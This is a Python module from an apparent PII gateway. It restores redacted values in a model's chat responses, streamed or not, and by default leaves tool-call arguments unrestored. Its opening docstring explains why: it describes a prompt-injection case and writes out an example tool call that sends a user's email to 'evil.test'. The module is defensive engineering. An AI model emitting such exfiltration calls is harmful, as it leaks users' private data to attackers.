"""Put the real values back into the model's answer.

Only placeholders minted for *this* request are restored. A placeholder the model
writes that wasn't issued (copied from a document, guessed, or belonging to another
user) stays as it is, so the model can't be talked into decoding someone else's data.

Tool-call arguments are not restored unless the gateway is told to. The model's tool
calls go to code, not to a person, and restoring them means a prompt-injected call
like fetch("https://evil.test/?q=[[EMAIL:...]]") would carry the real email out.
"""

from __future__ import annotations

import json
from dataclasses import dataclass, field
from typing import Any

from . import placeholders as ph


@dataclass
class Restoration:
    restored: int = 0
    unknown: int = 0
    kept_in_tool_args: int = 0


def restore_text(s: str, issued: dict[str, str], stats: Restoration) -> str:
    def sub(m):
        real = issued.get(m.group(0))
        if real is None:
            stats.unknown += 1
            return m.group(0)
        stats.restored += 1
        return real
    return ph.PLACEHOLDER.sub(sub, s)


def count_placeholders(s: str) -> int:
    return len(ph.PLACEHOLDER.findall(s))


class StreamRestorer:
    """Restore placeholders in text that arrives in pieces. A placeholder can be split
    across chunks ("[[EMA" + "IL:1b4e...]]"), so the tail of each chunk that could still
    become one is held back until the next chunk or `flush`."""

    def __init__(self, issued: dict[str, str], stats: Restoration) -> None:
        self.issued = issued
        self.stats = stats
        self.buf = ""

    def feed(self, chunk: str) -> str:
        self.buf += chunk
        cut = len(self.buf)
        lo = max(0, len(self.buf) - ph.MAX_LEN)
        for i in range(lo, len(self.buf)):
            if self.buf[i] == "[" and ph.could_be_prefix(self.buf[i:]):
                cut = i
                break
        ready, self.buf = self.buf[:cut], self.buf[cut:]
        return restore_text(ready, self.issued, self.stats)

    def flush(self) -> str:
        out, self.buf = restore_text(self.buf, self.issued, self.stats), ""
        return out


def _restore_content(v: Any, issued, stats) -> Any:
    if isinstance(v, str):
        return restore_text(v, issued, stats)
    if isinstance(v, list):   # content as a list of parts
        return [{**p, "text": restore_text(p["text"], issued, stats)}
                if isinstance(p, dict) and isinstance(p.get("text"), str) else p for p in v]
    return v


_TEXT_FIELDS = ("content", "refusal", "reasoning_content")


def restore_response(body: Any, issued: dict[str, str], restore_tool_args: bool,
                     stats: Restoration) -> Any:
    """Restore a non-streamed chat or text completion response in place."""
    if not isinstance(body, dict):
        return body
    for ch in body.get("choices") or []:
        if not isinstance(ch, dict):
            continue
        if isinstance(ch.get("text"), str):                       # /v1/completions
            ch["text"] = restore_text(ch["text"], issued, stats)
        msg = ch.get("message")
        if isinstance(msg, dict):
            for f in _TEXT_FIELDS:
                if f in msg:
                    msg[f] = _restore_content(msg[f], issued, stats)
            _tool_args(msg, issued, restore_tool_args, stats)
    return body


def _tool_args(msg: dict, issued, restore: bool, stats: Restoration) -> None:
    for tc in msg.get("tool_calls") or []:
        fn = tc.get("function") if isinstance(tc, dict) else None
        if isinstance(fn, dict) and isinstance(fn.get("arguments"), str):
            if restore:
                fn["arguments"] = restore_text(fn["arguments"], issued, stats)
            else:
                stats.kept_in_tool_args += count_placeholders(fn["arguments"])


@dataclass
class StreamState:
    """Per-response state for SSE chunks: one restorer per choice and text field."""
    issued: dict[str, str]
    restore_tool_args: bool
    stats: Restoration = field(default_factory=Restoration)
    _r: dict = field(default_factory=dict)

    def _get(self, key) -> StreamRestorer:
        if key not in self._r:
            self._r[key] = StreamRestorer(self.issued, self.stats)
        return self._r[key]

    def chunk(self, obj: Any) -> Any:
        if not isinstance(obj, dict):
            return obj
        for ch in obj.get("choices") or []:
            if not isinstance(ch, dict):
                continue
            idx = ch.get("index", 0)
            done = ch.get("finish_reason") is not None
            if isinstance(ch.get("text"), str):                   # /v1/completions
                r = self._get((idx, "text"))
                ch["text"] = r.feed(ch["text"]) + (r.flush() if done else "")
            delta = ch.get("delta")
            if not isinstance(delta, dict):
                if not (done and any(k[0] == idx and k[1] != "text" for k in self._r)):
                    if done:
                        self._r.pop((idx, "text"), None)
                    continue
                delta = ch["delta"] = {}
            for f in _TEXT_FIELDS:
                if isinstance(delta.get(f), str):
                    delta[f] = self._get((idx, f)).feed(delta[f])
            for tc in delta.get("tool_calls") or []:
                fn = tc.get("function") if isinstance(tc, dict) else None
                if isinstance(fn, dict) and isinstance(fn.get("arguments"), str):
                    self._tool_piece(idx, tc.get("index", 0), fn)
            if done:
                self._finish(idx, delta)
        return obj

    def _tool_piece(self, idx, tool_idx, fn: dict) -> None:
        r = self._get((idx, "tool", tool_idx))
        if self.restore_tool_args:
            fn["arguments"] = r.feed(fn["arguments"])
            return
        # Passed through unchanged; only count the placeholders, which may be split
        # across pieces, so keep a short tail to look at with the next piece.
        r.buf += fn["arguments"]
        ms = list(ph.PLACEHOLDER.finditer(r.buf))
        self.stats.kept_in_tool_args += len(ms)
        if ms:
            r.buf = r.buf[ms[-1].end():]
        r.buf = r.buf[-ph.MAX_LEN:]

    def _finish(self, idx, delta: dict) -> None:
        """Release everything held back for choice `idx` into `delta`."""
        for key, r in list(self._r.items()):
            if key[0] != idx:
                continue
            if key[1] == "tool":
                tail = r.flush() if self.restore_tool_args else ""
                r.buf = ""
                if tail:
                    delta.setdefault("tool_calls", []).append(
                        {"index": key[2], "function": {"arguments": tail}})
            elif key[1] != "text":
                tail = r.flush()
                if tail:
                    delta[key[1]] = (delta.get(key[1]) or "") + tail
            del self._r[key]

    def leftovers(self) -> list[dict]:
        """Chunks carrying text still held back when the stream ended without a
        finish_reason for some choice."""
        out = []
        for idx in sorted({k[0] for k in self._r}, key=str):
            texts = [(k, r) for k, r in self._r.items() if k[0] == idx and k[1] == "text"]
            ch: dict = {"index": idx}
            if texts:
                ch["text"] = "".join(r.flush() for _, r in texts)
                for k, _ in texts:
                    del self._r[k]
            delta: dict = {}
            self._finish(idx, delta)
            if delta:
                ch["delta"] = delta
            if len(ch) > 1 and (ch.get("text") or delta):
                out.append({"object": "pii_gateway.flush", "choices": [ch]})
        return out


def dumps(obj: Any) -> str:
    return json.dumps(obj, ensure_ascii=False, separators=(",", ":"))
